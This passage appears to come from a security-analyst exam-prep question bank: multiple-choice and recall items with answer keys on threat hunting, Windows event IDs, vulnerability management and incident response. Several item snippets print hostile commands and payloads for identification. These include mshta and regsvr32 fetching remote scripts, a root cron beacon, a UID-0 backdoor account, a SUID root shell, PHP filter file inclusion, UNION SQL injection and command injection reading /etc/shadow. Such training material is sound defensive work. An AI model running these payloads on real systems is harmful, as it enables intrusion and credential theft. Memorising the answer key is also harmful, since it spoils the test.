      ],
      answerIndex: 0,
      explanation: "An unvalidated `url` parameter returning a `302` redirect to an arbitrary external domain allows attackers to craft convincing phishing links."
    },
    {
      id: "cysa-127",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst reviews scheduled tasks and discovers a task running `mshta.exe http://198.51.100`. Why is `mshta.exe` flagged immediately?",
      options: [
        "mshta.exe is a Microsoft HTML Application LOLBin frequently abused to fetch and execute remote VBScript/JScript payloads in memory",
        "mshta.exe is exclusively used for GPU driver updates",
        "mshta.exe is a Linux kernel daemon",
        "mshta.exe only runs during BIOS POST"
      ],
      answerIndex: 0,
      explanation: "`mshta.exe` executes remote `.hta` scripts directly from URLs, making it a common proxy-execution LOLBin."
    },
    {
      id: "cysa-128",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary abusing Active Directory replication privileges (`DS-Replication-Get-Changes-All`) to pull password hashes from a Domain Controller without touching `lsass.exe`?",
      options: [
        "DCSync Attack",
        "AS-REP Roasting",
        "ARP Spoofing",
        "DNS Sinkholing"
      ],
      answerIndex: 0,
      explanation: "DCSync impersonates a Domain Controller to request password hashes via Active Directory replication protocols."
    },
    {
      id: "cysa-129",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact tracks recently opened files, folders, and network shares—including those stored on removable USB drives or remote servers—via `.lnk` shortcut files?",
      options: [
        "Windows LNK Files & Jump Lists",
        "Print Spooler Queue",
        "Swap File Pagefile.sys only",
        "Hosts File"
      ],
      answerIndex: 0,
      explanation: "LNK shortcut files and Jump Lists preserve target file paths, MAC addresses, and volume serial numbers of accessed files."
    },
    {
      id: "cysa-130",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which weakness classification system (maintained by MITRE) categorizes underlying software flaw types—such as CWE-79 for Cross-Site Scripting or CWE-89 for SQL Injection?",
      options: [
        "CWE (Common Weakness Enumeration)",
        "CVE (Common Vulnerabilities and Exposures)",
        "CPE (Common Platform Enumeration)",
        "CVSS (Common Vulnerability Scoring System)"
      ],
      answerIndex: 0,
      explanation: "CWE classifies the root coding or design weakness type, whereas CVE identifies individual disclosed vulnerability instances."
    },
    {
      id: "cysa-131",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web application penetration test reveals that an application's Cross-Origin Resource Sharing policy returns `Access-Control-Allow-Origin: *` alongside `Access-Control-Allow-Credentials: true` on an authenticated API endpoint. What is the risk?",
      options: [
        "Overly Permissive CORS Misconfiguration allowing untrusted origins to read authenticated API responses",
        "Physical BIOS firmware corruption",
        "DHCP IP address exhaustion",
        "BGP routing loop"
      ],
      answerIndex: 0,
      explanation: "Reflected arbitrary origins paired with credentials allow malicious websites to make authenticated cross-origin requests and read sensitive JSON responses."
    },
    {
      id: "cysa-132",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability scanning consideration requires coordinating with operations teams before scanning fragile ICS/OT devices, legacy printers, or unhardened embedded controllers?",
      options: [
        "Active intrusive scan probes can crash or disrupt availability on sensitive legacy/OT hardware",
        "Vulnerability scanners automatically wipe SSD drives on routers",
        "Scanners permanently overwrite BIOS firmware",
        "Active scans disable TLS 1.3 across the internet"
      ],
      answerIndex: 0,
      explanation: "Legacy OT/IoT TCP stacks often crash when hit by aggressive port/service probes, requiring passive monitoring or scheduled maintenance windows."
    },
    {
      id: "cysa-133",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident investigation, an analyst captures network traffic and observes encrypted TLS 1.3 sessions to a suspected C2 server. Which metadata can STILL be inspected without decrypting the payload?",
      options: [
        "TLS SNI (Server Name Indication), JA3/JA4 client fingerprints, certificate issuer/subject, and packet timing/sizes",
        "Plaintext HTTP POST body passwords",
        "Unencrypted SQL query strings inside the TLS payload",
        "Decrypted session cookies"
      ],
      answerIndex: 0,
      explanation: "Even with encrypted TLS payloads, SNI hostnames, certificate metadata, JA3/JA4 TLS handshake fingerprints, and flow cadence reveal C2 activity."
    },
    {
      id: "cysa-134",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which digital forensics concept ensures that an analyst documents the exact timezone (preferring UTC) across all firewall, cloud, and endpoint logs during timeline reconstruction?",
      options: [
        "Timestamp Normalization (UTC Alignment)",
        "Data Tokenization",
        "Key Escrow",
        "Split Tunneling"
      ],
      answerIndex: 0,
      explanation: "Converting all log sources to UTC prevents multi-hour timeline errors when correlating events across global servers and workstations."
    },
    {
      id: "cysa-135",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SIEM detection technique compares a host's current network or process behavior against its own historical 30-day rolling average rather than relying solely on static IOC hashes?",
      options: [
        "Behavioral Anomaly / Dynamic Baseline Detection",
        "Static MD5 Hash Blocklisting",
        "Manual Log Archiving",
        "Stateless Port Filtering"
      ],
      answerIndex: 0,
      explanation: "Dynamic baselining detects novel attacks (like unusual data spikes or off-hours admin activity) even when zero-day tools are used."
    },
    {
      id: "cysa-136",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a Kerberos TGT (Ticket-Granting Ticket) is requested (`A Kerberos authentication ticket (TGT) was requested`, useful for spotting AS-REP Roasting):",
      answers: ["4768"],
      explanation: "Event ID 4768 logs TGT requests; entries showing pre-authentication type `0` indicate accounts vulnerable to AS-REP Roasting."
    },
    {
      id: "cysa-137",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process modifies the Windows clipboard (`ClipboardChange`, useful for spotting clipboard hijackers):",
      answers: ["24"],
      explanation: "Sysmon Event ID 24 logs clipboard content changes captured by endpoint monitoring."
    },
    {
      id: "cysa-138",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when a user account is added to a security-enabled local group (such as the local Administrators group):",
      answers: ["4732"],
      explanation: "Event ID 4732 logs additions to local security groups like `Administrators` (4728 logs global groups)."
    },
    {
      id: "cysa-139",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux command-line audit log snippet below. Which post-exploitation persistence technique is being attempted?",
      snippet: `echo "* * * * * root /tmp/.hidden_beacon.sh" >> /etc/crontab`,
      options: [
        "Scheduled Cron Job Persistence",
        "Kernel Module Rootkit Compilation",
        "DNS Zone Transfer",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Appending an entry to `/etc/crontab` ensures the hidden script executes every minute with root privileges."
    },
    {
      id: "cysa-140",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line log snippet below. Which defense evasion or tampering action is occurring?",
      snippet: `bcdedit.exe /set {default} recoveryenabled No && bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures`,
      options: [
        "Disabling Windows Automatic Startup Recovery (Ransomware pre-encryption step)",
        "Enabling BitLocker TPM Boot Validation",
        "Configuring Windows Time Synchronization",
        "Installing a Signed Kernel Driver"
      ],
      answerIndex: 0,
      explanation: "Ransomware families routinely run `bcdedit` alongside `vssadmin` to prevent Windows from booting into recovery mode after encryption."
    },
    {
      id: "cysa-141",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP access log entry below from a reverse proxy. Which vulnerability is the client attempting to exploit?",
      snippet: `GET /index.php?page=php://filter/convert.base64-encode/resource=config.php HTTP/1.1`,
      options: [
        "Local File Inclusion (LFI) using PHP Stream Wrappers",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Using `php://filter` in an unvalidated `page` parameter allows attackers to Base64-encode and read raw PHP source files containing database credentials."
    },
    {
      id: "cysa-142",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst inspects parent-child process relationships in EDR telemetry and flags `w3wp.exe` (IIS Web Server) spawning `cmd.exe` or `whoami.exe`. Why is this high-confidence evidence of compromise?",
      options: [
        "Web server worker processes like w3wp.exe or apache2 should never spawn interactive command shells unless exploited via a web shell or RCE",
        "IIS automatically runs `whoami.exe` for every incoming HTTP GET request",
        "Windows Update requires `w3wp.exe` to launch `cmd.exe` every 5 minutes",
        "`w3wp.exe` is a local desktop text editor"
      ],
      answerIndex: 0,
      explanation: "Abnormal parent-child process lineage (web server or Office app spawning `cmd.exe`/`powershell.exe`) is one of the strongest behavioral indicators of exploitation."
    },
    {
      id: "cysa-143",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary harvesting plaintext passwords, Kerberos tickets, or SSH keys from scripts, configuration files, or SYSVOL Group Policy Preferences (`cpassword`)?",
      options: [
        "Unsecured Credentials / Credentials in Files",
        "DNS Cache Poisoning",
        "VLAN Hopping",
        "Smurf Flood"
      ],
      answerIndex: 0,
      explanation: "Searching network shares, `.env` files, and legacy GPO XML files for hardcoded credentials is a staple privilege-escalation step."
    },
    {
      id: "cysa-144",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records user-assisted program executions through Windows Explorer (such as double-clicking an executable), stored in ROT13-encoded registry keys?",
      options: [
        "UserAssist Registry Keys",
        "DNS Resolver Cache",
        "Print Spooler Logs",
        "DHCP Lease Table"
      ],
      answerIndex: 0,
      explanation: "UserAssist keys under `NTUSER.DAT` log GUI program execution counts and last-run timestamps."
    },
    {
      id: "cysa-145",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management metric or workflow tracks the time required to verify that a newly released security patch does not break critical business applications in a staging environment before production rollout?",
      options: [
        "Patch Testing & Change Control Validation Window",
        "DNS Sinkholing",
        "Memory Dump Acquisition",
        "BGP Route Flap"
      ],
      answerIndex: 0,
      explanation: "Testing patches in staging balances rapid remediation against operational stability before enterprise-wide deployment."
    },
    {
      id: "cysa-146",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A cloud security scan flags an IAM role attached to an EC2 web server with Action: * and Resource: *. What principle does this violate, and what is the primary risk?",
      options: [
        "Violates Least Privilege; if the web server is compromised via SSRF or RCE, the attacker gains full administrative control over the entire cloud account",
        "Violates RAID 5 parity; causes physical hard drive failure",
        "Violates BGP routing; causes local ARP storms",
        "Violates NTP sync; shifts system clocks by 10 years"
      ],
      answerIndex: 0,
      explanation: "Wildcard IAM permissions turn any single application flaw into a full cloud environment takeover."
    },
    {
      id: "cysa-147",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which web vulnerability finding occurs when an application uses predictable sequential session IDs or fails to issue a new session identifier after a user logs in?",
      options: [
        "Session Fixation / Predictable Session Token",
        "Directory Traversal",
        "SQL Injection",
        "Integer Overflow"
      ],
      answerIndex: 0,
      explanation: "Applications must regenerate cryptographically random session tokens upon authentication to prevent session fixation."
    },
    {
      id: "cysa-148",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an investigation into suspected data exfiltration, an analyst checks cloud storage audit logs (such as AWS S3 Server Access Logs or CloudTrail Data Events). Which API event indicates bulk data download?",
      options: [
        "High volume of GetObject API calls from an unusual IP or IAM principal",
        "Single CreateBucket call during initial provisioning",
        "Routine PutBucketTagging update",
        "Scheduled Lifecycle Expiration deletion"
      ],
      answerIndex: 0,
      explanation: "Anomalous spikes in `GetObject` or `ListObjects` calls indicate unauthorized enumeration and exfiltration of bucket contents."
    },
    {
      id: "cysa-149",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which forensic analysis technique recovers deleted files from unallocated disk space by searching for known file header and footer magic bytes (such as `%PDF` or `FFD8FF`) without relying on filesystem metadata?",
      options: [
        "File Carving",
        "Log Normalization",
        "Packet Fragmentation",
        "Data Tokenization"
      ],
      answerIndex: 0,
      explanation: "File carving reconstructs files directly from raw unallocated clusters using file signature headers and footers even after partition or MFT deletion."
    },
    {
      id: "cysa-150",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SOC efficiency metric measures the percentage of incoming alerts that require genuine analyst investigation versus false-positive noise?",
      options: [
        "Signal-to-Noise Ratio / True Positive Rate",
        "Mean Time Between Failures (MTBF)",
        "Recovery Point Objective (RPO)",
        "Annualized Rate of Occurrence (ARO)"
      ],
      answerIndex: 0,
      explanation: "Improving signal-to-noise ratio through detection engineering reduces analyst burnout and speeds up real incident triage."
    },
    {
      id: "cysa-151",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process is terminated (`ProcessTerminate`):",
      answers: ["5"],
      explanation: "Sysmon Event ID 5 logs process termination timestamps, helping analysts determine exact execution duration."
    },
    {
      id: "cysa-152",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a file is deleted on a monitored endpoint (`FileDelete` / `FileDeleteDetected`):",
      answers: ["23", "26"],
      explanation: "Sysmon Event ID 23 archives deleted files, while Event ID 26 logs file deletions without archiving."
    },
    {
      id: "cysa-153",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a Windows Firewall rule is added, modified, or deleted (`A change has been made to Windows Defender Firewall exception list`):",
      answers: ["4946", "4947", "4948"],
      explanation: "Event IDs 4946 (added), 4947 (modified), and 4948 (deleted) track changes to Windows Firewall rules often used to open C2 or RDP ports."
    },
    {
      id: "cysa-154",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery or lateral movement step is the attacker performing?",
      snippet: `qwinsta.exe /server:10.10.15.40`,
      options: [
        "Querying Active RDP Sessions on a Remote Host",
        "Deleting Windows Shadow Copies",
        "Clearing the Application Event Log",
        "Disabling BitLocker Encryption"
      ],
      answerIndex: 0,
      explanation: "`qwinsta` (or `query session`) lists active Remote Desktop sessions on remote servers so attackers can locate logged-in administrators to hijack or target."
    },
    {
      id: "cysa-155",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound HTTP proxy log snippet below. An internal workstation makes periodic POST requests to `/gate.php` on an IP address with no domain name and a hardcoded `Mozilla/4.0` User-Agent string. What does this indicate?",
      snippet: `POST http://198.51.100 HTTP/1.1 | User-Agent: Mozilla/4.0 (compatible; MSIE 6.0)`,
      options: [
        "Malware Command and Control (C2) Check-In with Outdated Hardcoded User-Agent",
        "Normal Google Chrome Auto-Update",
        "Authorized Microsoft 365 OneDrive Sync",
        "DHCP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Direct-to-IP HTTP POST beacons using obsolete User-Agent strings like MSIE 6.0 are classic indicators of malware C2 communication."
    },
    {
      id: "cysa-156",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux `/var/log/secure` snippet below. What suspicious account modification occurred?",
      snippet: `Dec 04 22:18:05 db01 useradd[8821]: new user: name=svc_backup, UID=0, GID=0, home=/root, shell=/bin/bash`,
      options: [
        "Creation of a Backdoor User Account Assigned Root Privileges (UID 0)",
        "Normal Read-Only Database Auditor Setup",
        "Automated Logrotate Compression",
        "SSH Public Key Revocation"
      ],
      answerIndex: 0,
      explanation: "Assigning UID 0 and GID 0 to a new account grants full root equivalence on Linux systems."
    },
    {
      id: "cysa-157",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst inspects signed Windows executables and notices a binary whose Authenticode digital signature status shows 'Invalid / Hash Mismatch'. What does this indicate?",
      options: [
        "The executable was modified, patched, or trojanized after it was signed by the publisher",
        "The binary is a brand-new Windows 11 kernel component",
        "The file is stored on a read-only DVD",
        "The system clock is synchronized with NTP"
      ],
      answerIndex: 0,
      explanation: "A broken Authenticode signature means bytes inside the binary were altered post-signing—a strong sign of binary trojanization."
    },
    {
      id: "cysa-158",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary registering a malicious Security Support Provider (SSP) DLL in `HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\Security Packages` so LSASS loads it and captures plaintext passwords on every logon?",
      options: [
        "Modify Authentication Process (Malicious SSP Persistence)",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Custom SSP DLLs loaded by `lsass.exe` intercept plaintext credentials whenever users authenticate to the host."
    },
    {
      id: "cysa-159",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact stores historical records of folders a user browsed in Windows Explorer—including deleted directories and network shares—inside `NTUSER.DAT` and `UsrClass.dat`?",
      options: [
        "Shellbags",
        "Hosts File",
        "Print Spooler Queue",
        "Boot Configuration Data (BCD)"
      ],
      answerIndex: 0,
      explanation: "Shellbags preserve Windows Explorer folder view preferences, proving directory access even after folders are deleted."
    },
    {
      id: "cysa-160",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability scanner configuration best practice prevents a scanner from locking out hundreds of Active Directory service accounts during authenticated Windows SMB/WMI scans?",
      options: [
        "Using a dedicated read-only scan service account with strong credentials and excluding brute-force credential guessing plugins",
        "Running anonymous SMB null-session password sprays every 5 minutes",
        "Disabling Active Directory account lockout policies globally",
        "Scanning only over UDP port 53"
      ],
      answerIndex: 0,
      explanation: "Dedicated scan credentials and disabling brute-force audit checks avoid triggering domain-wide account lockouts."
    },
    {
      id: "cysa-161",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which web application security vulnerability occurs when an application parses untrusted XML data with external entity resolution enabled, allowing local file disclosure (`/etc/passwd`) or internal port scanning?",
      options: [
        "XXE (XML External Entity) Injection",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "Disabling DTDs and external entity resolution in XML parsers completely remediates XXE."
    },
    {
      id: "cysa-162",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A cloud posture scan flags an AWS RDS database snapshot marked as 'Public' and an EBS volume created without encryption at rest. What is the immediate remediation priority?",
      options: [
        "Make the RDS snapshot private immediately and migrate data to an encrypted KMS-backed volume",
        "Expose port 3306 to 0.0.0.0/0 for faster diagnostics",
        "Disable AWS CloudTrail logging",
        "Delete all IAM password policies"
      ],
      answerIndex: 0,
      explanation: "Public cloud snapshots allow any external AWS account to copy the database directly."
    },
    {
      id: "cysa-163",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident response engagement, why must analysts avoid running incident response scripts or tools directly from an untrusted network share onto a compromised host without verifying hashes?",
      options: [
        "Compromised network shares or binaries could be tampered with by the adversary, tainting forensic integrity or spreading malware",
        "Network shares cannot store `.exe` files on Windows",
        "Running tools from a share automatically resets the BIOS",
        "SIEM agents block all local administrator commands"
      ],
      answerIndex: 0,
      explanation: "Analysts use clean, read-only, hash-verified forensic toolkits to preserve chain of custody and prevent contamination."
    },
    {
      id: "cysa-164",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which post-incident artifact provides non-technical executive leadership and legal counsel with a concise summary of business impact, root cause, timeline, and strategic remediation investments?",
      options: [
        "Executive Incident Summary Report",
        "Raw Hex Memory Dump",
        "Full Unfiltered PCAP File",
        "Sysmon XML Configuration Schema"
      ],
      answerIndex: 0,
      explanation: "Executive reporting translates technical forensic findings into clear business risk, financial/operational impact, and governance actions."
    },
    {
      id: "cysa-165",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which email security header or mechanism uses a cryptographic public key published in DNS to verify that an email's body and headers were not altered in transit?",
      options: [
        "DKIM (DomainKeys Identified Mail)",
        "SPF (Sender Policy Framework)",
        "SMTP Banner Greeting",
        "Reverse PTR Lookup"
      ],
      answerIndex: 0,
      explanation: "DKIM validates cryptographic message signatures (`d=` and `s=` tags) against the sending domain's DNS TXT public key."
    },
    {
      id: "cysa-166",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a user account is deleted (`A user account was deleted`):",
      answers: ["4726"],
      explanation: "Event ID 4726 logs account deletion—attackers sometimes delete temporary backdoor accounts after completing objectives."
    },
    {
      id: "cysa-167",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a raw disk read access (`RawAccessRead`, used by attackers to bypass file locks and copy `ntds.dit` or MFT):",
      answers: ["9"],
      explanation: "Sysmon Event ID 9 (`RawAccessRead`) alerts when a process reads directly from a volume (`\\\\.\\C:`), a technique used to steal locked Active Directory databases."
    },
    {
      id: "cysa-168",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when audit policy settings on a system are modified (`System audit policy was changed`, often used to blind logging):",
      answers: ["4719"],
      explanation: "Event ID 4719 indicates audit policy tampering—such as disabling logon or process creation auditing to evade SOC detection."
    },
     {
      id: "cysa-169",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux command-line audit log snippet below. Which post-exploitation persistence technique is being used?",
      snippet: `chmod +s /tmp/.rootshell`,
      options: [
        "Setting the SUID Bit on a Hidden Binary for Local Root Privilege Escalation",
        "Configuring Logrotate Compression",
        "Enabling SELinux Enforcing Mode",
        "Flushing IPTables Firewall Rules"
      ],
      answerIndex: 0,
      explanation: "Setting `chmod +s` (SUID) on a root-owned binary lets any unprivileged user execute it with root privileges."
    },
    {
      id: "cysa-170",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line log snippet below. Which reconnaissance technique is the attacker executing?",
      snippet: `whoami.exe /priv`,
      options: [
        "Enumerating Current Token Privileges (e.g., checking for SeImpersonatePrivilege)",
        "Clearing Windows Event Logs",
        "Disabling Windows Defender Firewall",
        "Creating a New Domain Admin Account"
      ],
      answerIndex: 0,
      explanation: "`whoami /priv` reveals privileges like `SeImpersonatePrivilege` or `SeBackupPrivilege` that enable local privilege escalation to SYSTEM."
    },
    {
      id: "cysa-171",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP access log snippet below from a web application firewall. Which attack is occurring?",
      snippet: `GET /api/user?id=105 UNION SELECT username,password_hash FROM admin_users-- HTTP/1.1`,
      options: [
        "UNION-Based SQL Injection",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "ARP Spoofing"
      ],
      answerIndex: 0,
      explanation: "`UNION SELECT` appends the results of an attacker-controlled query onto the application's original SQL query output."
    },
    {
      id: "cysa-172",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `svchost.exe` running from `C:\\Users\\Admin\\AppData\\Local\\Temp\\svchost.exe` with `explorer.exe` as its parent process. Why is this a guaranteed indicator of malware?",
      options: [
        "Legitimate svchost.exe only runs from C:\\Windows\\System32 and is always spawned by services.exe",
        "svchost.exe is a third-party browser plugin stored in AppData",
        "explorer.exe always launches svchost.exe from Temp on user login",
        "Windows 11 moved svchost.exe to user Temp folders"
      ],
      answerIndex: 0,
      explanation: "Masquerading under system process names (`svchost.exe`, `lsass.exe`) in wrong directories or with wrong parent processes (`services.exe` vs `explorer.exe`) immediately exposes malware."
    },
    {
      id: "cysa-173",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary abusing legitimate remote administration software (such as AnyDesk, ScreenConnect, or TeamViewer) installed on an endpoint to maintain persistent interactive C2 access?",
      options: [
        "Remote Access Software (RMM Tool Abuse)",
        "DNS Cache Poisoning",
        "VLAN Hopping",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Threat actors frequently install signed commercial RMM tools because they blend into administrative traffic and bypass antivirus signatures."
    },
    {
      id: "cysa-174",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact stores execution timestamps and full file paths of executed binaries inside the `SYSTEM` registry hive (`AppCompatCache`), even if the binary was deleted or never created a Prefetch file?",
      options: [
        "Shimcache (Application Compatibility Cache)",
        "Hosts File",
        "DNS Resolver Cache",
        "Print Spooler Queue"
      ],
      answerIndex: 0,
      explanation: "Shimcache (`AppCompatCache`) tracks executable metadata and last-modified timestamps for forensic timeline reconstruction."
    },
    {
      id: "cysa-175",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management metric tracks the percentage of critical CVEs remediated within the organization's defined Service Level Agreement (SLA) window (e.g., 14 days for Critical)?",
      options: [
        "Vulnerability Remediation SLA Compliance Rate",
        "Mean Time Between Failures (MTBF)",
        "Recovery Point Objective (RPO)",
        "Crossover Error Rate (CER)"
      ],
      answerIndex: 0,
      explanation: "Tracking SLA compliance holds system owners accountable for patching high-risk vulnerabilities within agreed timelines."
    },
    {
      id: "cysa-176",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web security scan flags that an application's JSON API endpoint accepts `Content-Type: text/plain` or form-encoded requests without validating a custom header or CSRF token. Which attack is possible?",
      options: [
        "Cross-Site Request Forgery (CSRF)",
        "Buffer Overflow",
        "ARP Cache Poisoning",
        "BGP Route Hijacking"
      ],
      answerIndex: 0,
      explanation: "Endpoints accepting simple cross-origin requests without anti-CSRF tokens or `SameSite` cookies allow malicious websites to trigger unauthorized state changes."
    },
    {
      id: "cysa-177",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which Kubernetes or container security finding occurs when a pod is deployed with `hostPID: true` and `hostNetwork: true`, exposing all host processes and network interfaces to the container?",
      options: [
        "Host Namespace Sharing / Container Isolation Escape Risk",
        "DNS Sinkholing",
        "Split-Horizon DNS",
        "Certificate Pinning"
      ],
      answerIndex: 0,
      explanation: "Sharing the host PID and network namespaces breaks container isolation and lets a compromised container inspect or kill host processes."
    },
    {
      id: "cysa-178",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident involving a compromised Windows server, an analyst captures a live memory image using WinPmem before shutting down or isolating the host. Which tool suite is standard for analyzing that RAM dump?",
      options: [
        "Volatility (Volatility 3)",
        "Nmap",
        "Gobuster",
        "Aircrack-ng"
      ],
      answerIndex: 0,
      explanation: "Volatility parses Windows, Linux, and macOS memory dumps to extract running processes, network connections, injected DLLs, and command history."
    },
    {
      id: "cysa-179",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which communication best practice should an incident response team follow when coordinating during an active ransomware or domain-compromise incident?",
      options: [
        "Use an out-of-band communication channel (such as an isolated messaging app or conference bridge) rather than compromised corporate email/Teams",
        "Broadcast containment plans inside the compromised Active Directory domain's main email list",
        "Post live admin credentials in a public ticket",
        "Shut down all external phone lines before notifying leadership"
      ],
      answerIndex: 0,
      explanation: "Adversaries frequently monitor internal email and chat during a breach; out-of-band channels keep response coordination confidential."
    },
    {
      id: "cysa-180",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which network forensic technique inspects packet inter-arrival times and payload sizes to identify automated C2 beacons even when the traffic uses standard HTTPS on port 443?",
      options: [
        "Beacon Cadence / Jitter Timing Analysis",
        "Static Port Number Blocking",
        "MAC Address Filtering",
        "Disk Defragmentation"
      ],
      answerIndex: 0,
      explanation: "Analyzing periodic callback intervals and low-variance packet sizes exposes C2 channels hiding inside normal HTTPS traffic."
    },
    {
      id: "cysa-181",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a Kerberos authentication ticket (TGT) fails (`Kerberos pre-authentication failed`, often seen during password spraying or AS-REP checks):",
      answers: ["4771"],
      explanation: "Event ID 4771 records failed Kerberos pre-authentication attempts on Domain Controllers."
    },
    {
      id: "cysa-182",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process connects to a named pipe (`PipeConnected`, paired with Event ID 17 to track lateral movement and C2):",
      answers: ["18"],
      explanation: "Sysmon Event ID 18 (`PipeConnected`) logs client connections to named pipes on local or remote systems."
    },
    {
      id: "cysa-183",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a directory service object (such as an Active Directory user or GPO) is accessed or modified when DS auditing is enabled:",
      answers: ["4662"],
      explanation: "Event ID 4662 (`An operation was performed on an object`) is key for detecting DCSync replication requests (`DS-Replication-Get-Changes-All`)."
    },
     {
      id: "cysa-184",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery or lateral movement step is the attacker executing?",
      snippet: `net view /all /domain`,
      options: [
        "Enumerating Shared Folders and Network Resources Across the Active Directory Domain",
        "Clearing Windows Defender Quarantine History",
        "Formatting Local Disk Partitions",
        "Resetting Kerberos krbtgt Account Passwords"
      ],
      answerIndex: 0,
      explanation: "`net view /all /domain` lists accessible SMB shares across domain hosts where attackers hunt for scripts, backups, and sensitive documents."
    },
    {
      id: "cysa-185",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound HTTP proxy log snippet below. An internal workstation sends small DNS-over-HTTPS POST requests every 30 seconds to an unapproved public DoH resolver IP bypassing internal DNS logging. What is this?",
      snippet: `POST https://1.1.1 HTTP/2 | Content-Type: application/dns-message`,
      options: [
        "DNS Sinkhole & Visibility Bypass via Unauthorized DNS-over-HTTPS (DoH)",
        "Normal Windows SMB File Transfer",
        "Authorized NTP Time Sync",
        "ARP Broadcast Storm"
      ],
      answerIndex: 0,
      explanation: "Malware and insiders use external DoH endpoints to hide C2 domain lookups from internal DNS monitoring and sinkholes."
    },
    {
      id: "cysa-186",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux web server log snippet below. Which vulnerability is being exploited?",
      snippet: `GET /api/ping?host=8.8.8.8%20%26%26%20cat%20/etc/shadow HTTP/1.1`,
      options: [
        "OS Command Injection (URL-encoded && command chaining)",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "`%20%26%26%20` decodes to ` && `, chaining `cat /etc/shadow` onto the backend `ping` command."
    },
    {
      id: "cysa-187",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst finds a scheduled task executing `regsvr32.exe /s /n /u /i:http://198.51.100 scrobj.dll`. Which technique is this?",
      options: [
